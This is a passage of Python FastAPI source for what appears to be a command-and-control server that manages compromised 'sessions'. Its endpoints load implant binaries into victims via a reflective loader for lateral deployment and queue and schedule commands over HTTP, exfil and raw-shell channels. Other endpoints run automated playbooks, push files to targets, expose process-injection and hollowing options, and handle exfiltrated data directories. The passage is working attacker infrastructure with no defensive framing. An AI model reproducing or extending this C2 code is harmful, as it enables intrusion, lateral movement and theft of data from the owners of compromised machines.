        raise HTTPException(404, "Build binary not found on disk — rebuild first")

    data = binary.read_bytes()
    if len(data) > 256 * 1024 * 1024:
        raise HTTPException(400, "Binary too large (max 256MB)")

    load_id = uuid.uuid4().hex
    raw_sid = http_sessions_rev.get(session_id, "")
    loader_pending[load_id] = (data, raw_sid)

    load_type = "elf" if is_linux else "pe"
    cmd_str = f"load:{load_type}:{load_id}"
    await log_action(user_id or "anonymous", "session_upgrade",
                     {"session_id": session_id, "build_id": body.build_id,
                      "size": len(data)}, session_id=session_id)

    via = getattr(session, "via", "shell")
    if _is_relay_session(session_id, via):
        sid = http_sessions_rev.get(session_id)
        if sid:
            prev = http_pending_cmds.get(sid, "")
            http_pending_cmds[sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
    elif via == "exfil":
        _queue_exfil_cmd(session_id, cmd_str)
    else:
        payload = f"\x01C2:{cmd_str}\n".encode()
        session.writer.write(payload)
        await session.writer.drain()

    return {"sent": "upgrade", "build_id": body.build_id,
            "session": session_id, "size": len(data), "binary": binary.name}


class DeployBody(BaseModel):
    build_id: str


@router.post("/api/sessions/{session_id}/deploy")
async def deploy_to_session(session_id: str, body: DeployBody, request: Request):
    """Lateral deploy: load a different implant through an existing session via reflective loader."""
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")

    db_row = await db.get_session_by_id(session_id)
    if not db_row:
        raise HTTPException(404, "Session not found")
    if not is_admin(request) and db_row.get("user_id") != user_id:
        raise HTTPException(404, "Session not found")
    if db_row.get("disconnected_at") is not None:
        raise HTTPException(400, "Session is offline")

    if not is_admin(request):
        perms = await db.get_user_permissions(user_id)
        if not check_feature_permission(perms, "upgrade_sessions"):
            raise HTTPException(403, "Deploy is disabled for your account")
    _guard_switch(db_row.get("campaign_id"))

    build = await db.get_build_by_id(body.build_id)
    if not build:
        raise HTTPException(404, "Build not found")

    from ..codegen.constants import get_output_dir as _god
    build_dir = _god() / body.build_id
    session_os = (db_row.get("os_type") or "windows").lower()
    is_linux = session_os == "linux"

    binary = None
    if build_dir.exists():
        for f in build_dir.iterdir():
            if not f.is_file():
                continue
            if is_linux and f.suffix == "" and not f.name.startswith("."):
                binary = f
                break
            elif not is_linux and f.suffix == ".exe":
                binary = f
                break

    if not binary or not binary.exists():
        raise HTTPException(404, "Build binary not found — rebuild first")

    data = binary.read_bytes()
    load_id = uuid.uuid4().hex
    raw_sid = http_sessions_rev.get(session_id, "")
    loader_pending[load_id] = (data, raw_sid)

    load_type = "elf" if is_linux else "pe"
    cmd_str = f"load:{load_type}:{load_id}"

    await log_action(user_id, "session_deploy",
                     {"session_id": session_id, "build_id": body.build_id, "size": len(data)},
                     session_id=session_id)

    # Dispatch via whichever channel the session uses
    session = shell_sessions.get(session_id)
    transport = db_row.get("transport_via") or (getattr(session, "via", "shell") if session else "shell")

    if transport == "http":
        sid = http_sessions_rev.get(session_id)
        if not sid:
            raise HTTPException(503, "HTTP session not currently polling")
        prev = http_pending_cmds.get(sid, "")
        http_pending_cmds[sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
    elif transport == "exfil":
        if not session:
            raise HTTPException(503, "Exfil session not live")
        _queue_exfil_cmd(session_id, cmd_str)
    else:
        if not session:
            raise HTTPException(503, "Session not connected")
        session.writer.write(f"\x01C2:{cmd_str}\n".encode())
        await session.writer.drain()

    return {"ok": True, "session_id": session_id, "build_id": body.build_id,
            "load_type": load_type, "binary": binary.name, "size": len(data)}


# ── Session Tags ──

class TagBody(BaseModel):
    tag: str


@router.post("/api/sessions/{session_id}/tags")
async def add_tag(session_id: str, body: TagBody, request: Request):
    await _authorize_session(session_id, request)
    user_id = get_request_user_id(request)
    await db.add_session_tag(session_id, body.tag, user_id)
    await log_action(user_id, "session_tag_add", {"session_id": session_id, "tag": body.tag})
    return {"ok": True}


@router.delete("/api/sessions/{session_id}/tags/{tag}")
async def remove_tag(session_id: str, tag: str, request: Request):
    await _authorize_session(session_id, request)
    await db.remove_session_tag(session_id, tag)
    return {"ok": True}


@router.get("/api/sessions/{session_id}/tags")
async def list_tags(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    return await db.get_session_tags(session_id)


# ── Session Notes ──

class NoteBody(BaseModel):
    text: str


@router.post("/api/sessions/{session_id}/notes")
async def add_note(session_id: str, body: NoteBody, request: Request):
    await _authorize_session(session_id, request)
    user_id = get_request_user_id(request)
    note = await db.add_session_note(session_id, user_id, body.text)
    await log_action(user_id, "session_note_add", {"session_id": session_id})
    return note


@router.get("/api/sessions/{session_id}/notes")
async def list_notes(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    return await db.get_session_notes(session_id)


@router.delete("/api/sessions/{session_id}/notes/{note_id}")
async def delete_note(session_id: str, note_id: str, request: Request):
    user_id = get_request_user_id(request)
    if not is_admin(request):
        raise HTTPException(403, "Admin only")
    await db.delete_session_note(note_id)
    return {"ok": True}


# ── Session Locks ──

@router.post("/api/sessions/{session_id}/lock")
async def lock_session(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    user_id = get_request_user_id(request)
    ok = await db.lock_session(session_id, user_id)
    if not ok:
        raise HTTPException(409, "Session locked by another operator")
    await log_action(user_id, "session_lock", {"session_id": session_id})
    return {"ok": True}


@router.delete("/api/sessions/{session_id}/lock")
async def unlock_session(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    user_id = get_request_user_id(request)
    if is_admin(request):
        await db.unlock_session(session_id)
    else:
        await db.unlock_session(session_id, user_id)
    return {"ok": True}


@router.get("/api/sessions/{session_id}/lock")
async def get_lock(session_id: str, request: Request):
    lock = await db.get_session_lock(session_id)
    return lock or {"locked": False}


@router.get("/api/sessions/{session_id}/capabilities")
async def get_session_capabilities(session_id: str, request: Request):
    import json as _json
    user_id = get_request_user_id(request)
    admin = is_admin(request)

    sess_obj = shell_sessions.get(session_id)
    if sess_obj is not None and not admin and getattr(sess_obj, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")

    row = await db.get_session_by_id(session_id)
    if row is None and sess_obj is None:
        raise HTTPException(404, "Session not found")
    if row is not None and not admin and row.get("user_id") != user_id:
        raise HTTPException(404, "Session not found")

    build_token = (row or {}).get("build_token")
    if not build_token:
        return {"capabilities": []}

    build = await db.get_build_by_token(build_token)
    if not build:
        return {"capabilities": []}

    config_str = build.get("config_json", "{}")
    try:
        config = _json.loads(config_str) if isinstance(config_str, str) else config_str
    except Exception:
        return {"capabilities": []}

    caps = [c["name"] if isinstance(c, dict) else c for c in config.get("capabilities", [])]
    modules_info = {}
    for mod in config.get("modules", []):
        mname = mod.get("name") if isinstance(mod, dict) else None
        if mname == "process_inject":
            opts = mod.get("options", {})
            modules_info["process_inject"] = {
                "techniques": opts.get("techniques", ["classic"]),
                "inject_on_startup": bool(opts.get("inject_on_startup", False)),
                "startup_technique": opts.get("startup_technique", "hollow"),
            }
    return {"capabilities": caps, "modules": modules_info}


@router.post("/api/sessions/{session_id}/shell/stop")
async def shell_stop(session_id: str, request: Request):
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")

    via = getattr(session, 'via', 'shell')
    if _is_relay_session(session_id, via):
        sid = http_sessions_rev.get(session_id)
        if sid:
            http_shell_inputs[sid] = []
            old_q = http_shell_outputs.get(sid)
            if old_q is not None:
                try:
                    old_q.put_nowait(None)
                except Exception:
                    pass
            http_shell_outputs[sid] = asyncio.Queue()
    elif via == 'exfil' and getattr(session, 'shell_writer', None):
        try:
            session.shell_writer.write(b"\x03\n")
            await session.shell_writer.drain()
        except Exception:
            pass

    return {"ok": True}


# ── Scheduled Commands ──

class ScheduleBody(BaseModel):
    session_id: str
    command: str
    arg: str = ""
    cron: str


@router.get("/api/schedules")
async def list_schedules(request: Request, session_id: str = None):
    return await db.get_scheduled_commands(session_id=session_id)


@router.post("/api/schedules")
async def create_schedule(body: ScheduleBody, request: Request):
    user_id = get_request_user_id(request)
    session = shell_sessions.get(body.session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    if not is_admin(request):
        perms = await db.get_user_permissions(user_id)
        if not check_feature_permission(perms, "scheduler"):
            raise HTTPException(403, "Scheduled commands are disabled for your account")
    cmd = body.command.strip()
    if not cmd or not cmd.replace("_", "").isalpha():
        raise HTTPException(400, "Invalid command name")
    cron = body.cron.strip()
    if not cron:
        raise HTTPException(400, "Cron expression required")

    from ..scheduler import next_cron_time
    next_run = next_cron_time(cron)
    if next_run is None:
        raise HTTPException(400, "Invalid cron expression")

    sid = await db.create_scheduled_command(
        session_id=body.session_id, command=cmd, arg=body.arg.strip(),
        schedule_cron=cron, next_run=next_run, created_by=user_id)
    await log_action(user_id or "anonymous", "schedule_create",
                     {"schedule_id": sid, "session_id": body.session_id, "cmd": cmd, "cron": cron})
    return {"id": sid, "next_run": next_run}


@router.delete("/api/schedules/{sched_id}")
async def delete_schedule(sched_id: str, request: Request):
    await db.delete_scheduled_command(sched_id)
    return {"ok": True}


@router.post("/api/schedules/{sched_id}/toggle")
async def toggle_schedule(sched_id: str, request: Request):
    schedules = await db.get_scheduled_commands()
    sched = next((s for s in schedules if s["id"] == sched_id), None)
    if sched is None:
        raise HTTPException(404, "Schedule not found")
    new_state = not bool(sched.get("enabled", 1))
    await db.toggle_scheduled_command(sched_id, new_state)
    return {"ok": True, "enabled": new_state}


# ── Playbooks ──

class PlaybookBody(BaseModel):
    name: str
    description: str = ""
    trigger_type: str = "manual"
    trigger_config: str = ""
    steps: list[dict]
    enabled: bool = True


@router.get("/api/playbooks")
async def list_playbooks(request: Request):
    user_id = get_request_user_id(request)
    filter_uid = None if is_admin(request) else user_id
    return await db.get_playbooks(user_id=filter_uid)


@router.get("/api/playbooks/examples")
async def get_examples(request: Request):
    from ..playbook import EXAMPLE_PLAYBOOKS
    return EXAMPLE_PLAYBOOKS


@router.post("/api/playbooks")
async def create_playbook(body: PlaybookBody, request: Request):
    user_id = get_request_user_id(request)
    import json
    pid = await db.create_playbook(
        name=body.name, description=body.description,
        trigger_type=body.trigger_type, trigger_config=body.trigger_config,
        steps_json=json.dumps(body.steps), created_by=user_id)
    await log_action(user_id or "anonymous", "playbook_create",
                     {"playbook_id": pid, "name": body.name})
    return {"id": pid}


@router.get("/api/playbooks/{pb_id}")
async def get_playbook(pb_id: str, request: Request):
    pb = await db.get_playbook(pb_id)
    if not pb:
        raise HTTPException(404, "Playbook not found")
    return pb


@router.put("/api/playbooks/{pb_id}")
async def update_playbook_route(pb_id: str, body: PlaybookBody, request: Request):
    import json
    await db.update_playbook(
        pb_id, name=body.name, description=body.description,
        trigger_type=body.trigger_type, trigger_config=body.trigger_config,
        steps_json=json.dumps(body.steps), enabled=body.enabled)
    return {"ok": True}


@router.delete("/api/playbooks/{pb_id}")
async def delete_playbook_route(pb_id: str, request: Request):
    await db.delete_playbook(pb_id)
    return {"ok": True}


@router.post("/api/playbooks/{pb_id}/toggle")
async def toggle_playbook(pb_id: str, request: Request):
    pb = await db.get_playbook(pb_id)
    if not pb:
        raise HTTPException(404, "Playbook not found")
    new_state = not bool(pb.get("enabled", 1))
    await db.update_playbook(pb_id, enabled=new_state)
    return {"ok": True, "enabled": new_state}


@router.post("/api/playbooks/{pb_id}/run/{session_id}")
async def run_playbook(pb_id: str, session_id: str, request: Request):
    user_id = get_request_user_id(request)
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")
    if not is_admin(request):
        perms = await db.get_user_permissions(user_id)
        if not check_feature_permission(perms, "playbooks"):
            raise HTTPException(403, "Playbooks are disabled for your account")
    pb = await db.get_playbook(pb_id)
    if not pb:
        raise HTTPException(404, "Playbook not found")

    from ..playbook import execute_playbook
    asyncio.create_task(execute_playbook(pb_id, session_id))
    await log_action(user_id or "anonymous", "playbook_run",
                     {"playbook_id": pb_id, "session_id": session_id})
    return {"ok": True, "message": "Playbook execution started"}


# ── Command queue endpoints ──────────────────────────────────────────────────

def _get_queue(session_id: str) -> list[str]:
    """Return the current pending command queue for a session as a list."""
    sid = http_sessions_rev.get(session_id)
    if not sid:
        return []
    raw = http_pending_cmds.get(sid, "")
    return [c for c in raw.split("\n") if c.strip()]


def _set_queue(session_id: str, cmds: list[str]) -> None:
    sid = http_sessions_rev.get(session_id)
    if not sid:
        return
    joined = "\n".join(c for c in cmds if c.strip())
    if joined:
        http_pending_cmds[sid] = joined
    else:
        http_pending_cmds.pop(sid, None)


@router.get("/api/sessions/{session_id}/queue")
async def get_queue(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    return {"queue": _get_queue(session_id)}


@router.delete("/api/sessions/{session_id}/queue")
async def clear_queue(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    _set_queue(session_id, [])
    return {"ok": True}


@router.delete("/api/sessions/{session_id}/queue/{index}")
async def remove_queue_item(session_id: str, index: int, request: Request):
    await _authorize_session(session_id, request)
    cmds = _get_queue(session_id)
    if index < 0 or index >= len(cmds):
        raise HTTPException(400, "Index out of range")
    cmds.pop(index)
    _set_queue(session_id, cmds)
    return {"ok": True, "queue": cmds}


class QueueAddRequest(BaseModel):
    cmd: str
    arg: str = ""


@router.post("/api/sessions/{session_id}/queue")
async def add_to_queue(session_id: str, req: QueueAddRequest, request: Request):
    await _authorize_session(session_id, request)
    cmd = req.cmd.strip()
    if not cmd or not cmd.replace("_", "").isalpha():
        raise HTTPException(400, "Invalid command name")
    arg = req.arg.strip()
    cmd_str = f"{cmd}:{arg}" if arg else cmd
    cmds = _get_queue(session_id)
    cmds.append(cmd_str)
    _set_queue(session_id, cmds)
    return {"ok": True, "queue": cmds}


# ── File Push ──

_upload_pending: dict[str, bytes] = {}


@router.post("/api/sessions/{session_id}/upload")
async def upload_to_session(session_id: str, request: Request,
                             file: UploadFile = File(...),
                             dest_path: str = Form(...)):
    session = shell_sessions.get(session_id)
    if session is None:
        raise HTTPException(404, "Session not found")
    user_id = get_request_user_id(request)
    if not is_admin(request) and getattr(session, "user_id", None) != user_id:
        raise HTTPException(404, "Session not found")

    data = await file.read()
    if not data:
        raise HTTPException(400, "Empty file")
    if len(data) > 500 * 1024 * 1024:
        raise HTTPException(400, "File too large (max 500MB)")

    upload_id = uuid.uuid4().hex
    _upload_pending[upload_id] = data

    cmd_str = f"fs:push:{upload_id}:{dest_path}"
    via = getattr(session, "via", "shell")
    if _is_relay_session(session_id, via):
        sid = http_sessions_rev.get(session_id)
        if sid:
            prev = http_pending_cmds.get(sid, "")
            http_pending_cmds[sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
    elif via == "exfil":
        _queue_exfil_cmd(session_id, cmd_str)
    else:
        session.writer.write(f"\x01C2:{cmd_str}\n".encode())
        await session.writer.drain()

    await log_action(user_id or "anonymous", "session_push_file",
                     {"session_id": session_id, "filename": file.filename,
                      "dest": dest_path, "size": len(data)}, session_id=session_id)
    return {"upload_id": upload_id, "filename": file.filename, "size": len(data)}


@router.get("/api/sessions/{session_id}/staged/{upload_id}")
async def fetch_staged_upload(session_id: str, upload_id: str):
    data = _upload_pending.pop(upload_id, None)
    if data is None:
        raise HTTPException(404, "Not found or already fetched")
    return Response(content=data, media_type="application/octet-stream")


# ── Session Deletion ──

@router.delete("/api/sessions/{session_id}/exfil")
async def delete_session_exfil(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    user_id = get_request_user_id(request)
    exfil_path = get_exfil_dir() / session_id
    if exfil_path.exists():
        shutil.rmtree(exfil_path, ignore_errors=True)
    await log_action(user_id or "anonymous", "session_exfil_delete",
                     {"session_id": session_id})
    return {"ok": True, "deleted": session_id}


@router.delete("/api/sessions/{session_id}")
async def delete_session_record(session_id: str, request: Request):
    await _authorize_session(session_id, request)
    user_id = get_request_user_id(request)
    exfil_path = get_exfil_dir() / session_id
    if exfil_path.exists():
        shutil.rmtree(exfil_path, ignore_errors=True)
    await close_session(session_id)
    await db.delete_session(session_id)
    await log_action(user_id or "anonymous", "session_delete",
                     {"session_id": session_id})
    return {"ok": True, "deleted": session_id}
